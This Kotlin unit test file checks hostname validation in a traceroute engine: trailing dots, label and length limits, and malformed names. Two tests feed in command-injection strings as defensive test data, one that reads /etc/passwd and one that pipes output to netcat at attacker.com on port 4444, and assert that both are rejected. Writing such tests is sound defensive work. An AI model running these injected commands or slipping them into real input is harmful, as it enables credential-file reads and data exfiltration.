package com.ventouxlabs.netlens.feature.traceroute.engine

import kotlinx.coroutines.flow.first
import kotlinx.coroutines.flow.toList
import kotlinx.coroutines.test.runTest
import org.junit.jupiter.api.Test
import org.junit.jupiter.api.assertThrows

class TracerImplTest {

    private val tracer = TracerImpl()

    // No hops are asked for, so these check the host and start no ping process.
    @Test
    fun `a fully qualified name with one trailing dot is accepted`() = runTest {
        tracer.trace("localhost.", maxHops = 0).toList()
    }

    @Test
    fun `the length limit does not count the trailing dot`() = runTest {
        val label = "a".repeat(63)
        val longest = "$label.$label.$label.${"a".repeat(61)}"

        tracer.trace("$longest.", maxHops = 0).toList()
        listOf("${longest}a", "${longest}a.").forEach {
            assertThrows<IllegalArgumentException> { tracer.trace(it, maxHops = 0).toList() }
        }
    }

    @Test
    fun `a trailing dot admits nothing else`() = runTest {
        listOf(
            ".", "..", "nas.local..", "nas..local.", ".nas.local.", "nas-.local.", "-nas.local.",
            "nas_1.local.", "nas.local. ", "nas.local.\n", "nas.local./x", "8.8.8.8.", "127.1.", "123.",
        ).forEach {
            assertThrows<IllegalArgumentException>(it) { tracer.trace(it, maxHops = 0).toList() }
        }
    }

    @Test
    fun `blank host throws IllegalArgumentException`() = runTest {
        assertThrows<IllegalArgumentException> {
            tracer.trace("").first()
        }
    }

    @Test
    fun `host starting with dash throws IllegalArgumentException`() = runTest {
        assertThrows<IllegalArgumentException> {
            tracer.trace("-malicious.com").first()
        }
    }

    @Test
    fun `host with shell injection throws IllegalArgumentException`() = runTest {
        assertThrows<IllegalArgumentException> {
            tracer.trace("; cat /etc/passwd").first()
        }
    }

    @Test
    fun `host with pipe throws IllegalArgumentException`() = runTest {
        assertThrows<IllegalArgumentException> {
            tracer.trace("8.8.8.8 | nc attacker.com 4444").first()
        }
    }

    @Test
    fun `host exceeding 253 chars throws IllegalArgumentException`() = runTest {
        val longHost = "a".repeat(254) + ".com"
        assertThrows<IllegalArgumentException> {
            tracer.trace(longHost).first()
        }
    }

}
